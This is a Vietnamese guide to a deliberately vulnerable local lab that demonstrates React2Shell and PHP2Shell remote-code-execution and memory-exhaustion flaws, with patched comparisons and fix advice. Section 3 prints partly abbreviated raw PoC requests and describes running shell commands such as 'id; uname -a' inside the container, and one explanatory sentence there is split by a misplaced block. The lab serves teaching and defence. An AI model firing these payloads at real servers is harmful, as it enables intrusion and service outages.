# Hướng dẫn sử dụng — CVE Multi-Lab (DVWA-style)

> ⚠️ Lab **cố tình dính lỗi**, chỉ chạy local/LAN cách ly. Không trỏ PoC ra
> ngoài, không publish port 8080 lên Internet.

---

## 1. TL;DR

```powershell
cd c:\...\cve-multi-lab

.\run.ps1        # PowerShell
run.cmd          # cmd.exe (hoặc double-click) - wrapper gọi powershell
# → mở http://localhost:8080/
```

> Trong **cmd.exe** thì `.\run.ps1` KHÔNG chạy được (cmd không hiểu .ps1).
> Dùng `run.cmd`, hoặc `powershell -NoProfile -ExecutionPolicy Bypass -File .\run.ps1`.

Trong UI: chọn lỗ hổng ở cột trái → chọn **⚠ Vulnerable** / **🛡 Patched**
→ bấm **🚀 Fire PoC** → đọc verdict.

---

## 2. Lần đầu chạy

**Yêu cầu**

| Thứ | Ghi chú |
|---|---|
| Docker Desktop | đang chạy (`docker info` trả về) |
| PowerShell 5.1+ | để chạy `run.ps1` |
| RAM trống | ~2 GB cho 4 container |
| Internet | chỉ lần build đầu (pull image + npm install) |

**Chạy**

```powershell
cd cve-multi-lab
.\run.ps1
```

Lần đầu mất 2–4 phút: pull `node:20-alpine`, `php:8.4.26-apache`,
`php:8.4.27-apache`, `npm install` cho lab React.

Nếu PowerShell chặn script:

```powershell
powershell -NoProfile -ExecutionPolicy Bypass -File .\run.ps1
```

**Kiểm tra**

```powershell
curl.exe http://127.0.0.1:8080/api/labs
```

Phải thấy 2 lab, `reachable: true`, `mode: vulnerable`.

---

## 3. Dùng UI

### 3.1 Bố cục

| Khu vực | Ý nghĩa |
|---|---|
| Sidebar trái | Danh sách lỗ hổng + badge `vulnerable` / `patched` / `offline` |
| Header phải | Tên lab, CVE, badge mức độ (10.0 / 9.8 CRITICAL) |
| Thẻ “Thông tin lab” | CVE, mức độ, loại, phiên bản, stack, trạng thái |
| Segmented control | `⚠ Vulnerable` ↔ `🛡 Patched` |
| `🚀 Fire PoC` | Chạy payload benign |
| Thẻ “Kết quả” | Verdict + evidence + raw JSON |

### 3.2 Quy trình học 1 lỗ hổng

1. Chọn lab ở sidebar.
2. Để **⚠ Vulnerable** → bấm **🚀 Fire PoC** → verdict **đỏ/bad**.
3. Đọc bảng evidence: thông số nào chứng minh khai thác.
4. Bấm **🛡 Patched** (React mất ~10–60 s để đổi bản) → bấm **Fire PoC** →
   verdict **xanh/good**.
5. Bấm **⚠ Vulnerable** để quay lại, lặp lại.

### 3.3 React2Shell

| Mode | Kỳ vọng |
|---|---|
| Vulnerable 19.1.1 | `RCE TRIGGERED (qua HTTP)`, `console_log` chứa `RCE_MARKER_7x7+1=50`, client không nhận response |
| Patched 19.1.2 | `Không trigger`, HTTP 200 sau vài ms, `console_log=[]` |

Trong thẻ Kết quả có khối **“Payload gửi lên server (raw HTTP request)”** — đây
chính là bytes portal gửi tới `POST /action`:

```http
POST /action HTTP/1.1
Host: react2shell
Content-Type: multipart/form-data; boundary=----portal55182...
Content-Length: 720

------portal55182...
Content-Disposition: form-data; name="0"

"$1"
------portal55182...
Content-Disposition: form-data; name="4"

{"_prefix":"console.log(\"RCE_MARKER_7x7+1=\" + (7*7+1));//", ...}
------portal55182...--
```

Và mục `1..4` trong evidence mô tả vòng đời request: portal gửi → client thấy
gì → server ghi nhận gì → console server.

Đọc thêm: chuỗi `RCE_MARKER_7x7+1=50` **không** có trong payload — nó chỉ xuất

**Chạy lệnh thật trong lab (RCE):**

1. Nhập lệnh vào ô **“RCE thật (chỉ lab)”** — mặc định `id; hostname; uname -a; cat /etc/hostname`.
2. Bấm **▶ Chạy lệnh (RCE)**.
3. Đọc `4. output (tu console server)` — đó là stdout thật của container.

```text
uid=0(root) gid=0(root) groups=0(root)
4f43845ed3cb
Linux 4f43845ed3cb ... x86_64 Linux
```

Bấm **🛡 Patched** rồi chạy lại → “Bản vá chặn payload”, output rỗng.
Chỉ chạy trong container lab, không ảnh hưởng host.

hiện khi Node tính `7*7+1`, tức code đã chạy.

### 3.4 PHP2Shell

| Mode | Kỳ vọng |
|---|---|
| Vulnerable 8.4.26 | `OOM truoc application code`, HTTP **500** sau ~60ms, cross-check sang bản vá `200` |
| Patched 8.4.27 | `Request xu ly binh thuong`, HTTP **200** sau ~45ms, cross-check sang bản dính `500` |

Trong thẻ Kết quả có khối **“Payload gửi lên server (raw HTTP request)”**. Request
này ~19 MB nên portal chỉ hiển thị phần đầu + phần cuối, chỗ giữa ghi rõ số byte
bị rút gọn:

```http
POST / HTTP/1.1
Host: php2shell
Content-Type: multipart/form-data; boundary=----portal109618...
Content-Length: 19033951

------portal109618...
Content-Disposition: form-data; name="f0[k0][k1][k2][k3]"

v
------portal109618...
Content-Disposition: form-data; name="h0"
X-Pad-0: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
X-Pad-1: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
... (200.000 header)
------portal109618...
Content-Disposition: form-data; name="u0_0[k]"; filename=""
Content-Type: application/octet-stream

```

Đây là **tiền đề RCE** (OOM trong `php_request_startup()` trước khi app chạy),
không phải shell. Xem README mục 8.

---

## 4. Dùng API (không cần UI)

```powershell
# danh sách lab
curl.exe http://127.0.0.1:8080/api/labs

# đổi mức
curl.exe -X POST -H "content-type: application/json" -d "{\"mode\":\"patched\"}" `
  http://127.0.0.1:8080/api/labs/react2shell/mode

# bắn PoC
curl.exe -X POST http://127.0.0.1:8080/api/labs/php2shell/fire
```

`verdict`: `VULNERABLE` | `PATCHED` | `NOT_TRIGGERED` | `ERROR`.

---

## 5. Kiểm chứng bằng tay (không tin UI)

### 5.1 PHP: app có chạy hay không

```powershell
docker exec cvelab-php2shell sh -c 'rm -f /tmp/boot_marker.log'
# bấm Fire PoC trong UI (hoặc gọi API)
docker exec cvelab-php2shell sh -c 'cat /tmp/boot_marker.log 2>/dev/null || echo EMPTY'
```

`EMPTY` = request gây OOM **trước** application code.

> Gọi API `fire` luôn chạy cross-check sang container còn lại, nên container
> patched có thể có marker — đó là bình thường.

### 5.2 PHP: log OOM

```powershell
docker logs --tail 20 cvelab-php2shell
docker logs --tail 20 cvelab-php2shell-patched
```

| Bản | Log |
|---|---|
| 8.4.26 | `PHP Fatal error: Allowed memory size of 16777216 bytes exhausted ... in Unknown on line 0` |
| 8.4.27 | `PHP Warning: Actual POST length does not match Content-Length ...` |

### 5.3 React: phiên bản đang chạy

```powershell
curl.exe http://127.0.0.1:8080/api/labs/react2shell
# hoặc vào thẳng container
docker exec cvelab-react2shell node -e "console.log(require('react-server-dom-webpack/package.json').version)"
```

---

## 6. Tinh chỉnh lab

### 6.1 PHP

`labs/php2shell/lab.ini`:

```ini
memory_limit=16M     ; giảm 2M để OOM nhanh hơn
post_max_size=1M     ; thấp để thấy rõ bypass bằng chunked
```

Áp dụng:

```powershell
docker compose up -d --build php2shell php2shell-patched
```

### 6.2 Cường độ payload PHP

Trong `portal/server.js`:

```js
const PHP_POC = { headers: 200000, parts: 2, empties: 200, nest: 4, rounds: 2 };
```

Tăng `headers` nếu verdict không đỏ; `rounds` để lấy nhiều mẫu.

### 6.3 React

Payload nằm trong `labs/react2shell/server.js` (`POC_PAYLOAD`). Sửa `_prefix`
thì phải sửa luôn marker mà server so khớp trong `console_log`.

---

## 7. Vòng đời

```powershell
.\run.ps1              # up + mở browser
.\run.ps1 -Rebuild     # build lại toàn bộ (sau khi sửa Dockerfile)
.\run.ps1 -Logs        # log portal
.\run.ps1 -Down        # tắt + xoá container/network của lab này
```

Đổi port:

```powershell
.\run.ps1 -Port 9090
```

Dọn sạch image (tuỳ chọn):

```powershell
docker image rm cve-multi-lab-portal cve-multi-lab-react2shell `
  cve-multi-lab-php2shell cve-multi-lab-php2shell-patched
```

---

## 8. Troubleshooting

| Triệu chứng | Nguyên nhân / xử lý |
|---|---|
| `.\run.ps1` trong **cmd.exe** không chạy | cmd không hiểu `.ps1`. Dùng `run.cmd`, hoặc `powershell -NoProfile -ExecutionPolicy Bypass -File .\run.ps1` |
| `cannot be loaded because running scripts is disabled` | `powershell -ExecutionPolicy Bypass -File .\run.ps1` (không cần đổi policy hệ thống) |
| Double-click `run.ps1` mở notepad | Dùng `run.cmd` |
| `php2shell` cứ `Restarting (127)` | `start.sh` bị CRLF. Fix: đổi sang LF rồi `-Rebuild` |
| Sidebar badge `offline` | container chưa healthy: `docker compose ps`, `docker compose logs <svc>` |
| Bấm Fire không phản hồi | portal đang build/restart; xem `.\run.ps1 -Logs` |
| React đổi Patched báo lỗi | image chưa có npm cache → `-Rebuild` |
| React đổi Patched rất chậm | `npm install` chạy thật; lần đầu có thể 30–60 s |
| Port 8080 bận | `.\run.ps1 -Port 9090` |
| UI vẫn hiện kết quả cũ | Ctrl+F5 (portal đã reset khi đổi lab, nhưng browser có thể cache) |
| Verdict PHP không đỏ | tăng `headers` trong `PHP_POC`, hoặc giảm `memory_limit` |

---

## 9. Cách fix (hệ thống thật)

### React2Shell — CVE-2025-55182
1. `react` + `react-server-dom-webpack/-turbopack/-parcel` → `19.0.1 / 19.1.2 / 19.2.1`+.
2. Next.js → `14.2.35 / 15.0.8 / 15.1.12 / 15.2.9 / 15.3.9 / 15.4.11 / 15.5.10 / 16.0.11 / 16.1.5`.
3. Nhớ: Next vendor React riêng, `npm audit` không tự báo — kiểm bằng
   `node -e "console.log(require('next/package.json').version)"`.

### PHP2Shell — CVE-2026-109618
1. Nâng PHP `8.2.35 / 8.3.36 / 8.4.27 / 8.5.12`+ (bắt buộc).
2. Vá kèm GHSA-6wmf-4rv5-p3rp.
3. Tạm thời: `memory_limit=-1` ở admin + restart mọi worker; `post_max_size`
   nhỏ + frontend chặn decoded size; giảm `max_input_nesting_level`; giới hạn
   part/header/upload; chặn multipart nếu không dùng; không dùng
   `RLIMIT_AS`/`RLIMIT_DATA`; rà `.htaccess`/`php_value`.

---

## 10. An toàn

- Chỉ bind trong lab; đừng publish `8080` ra Internet.
- Không copy `lab.ini`/config lab sang production.
- Xoá lab khi học xong: `.\run.ps1 -Down`.
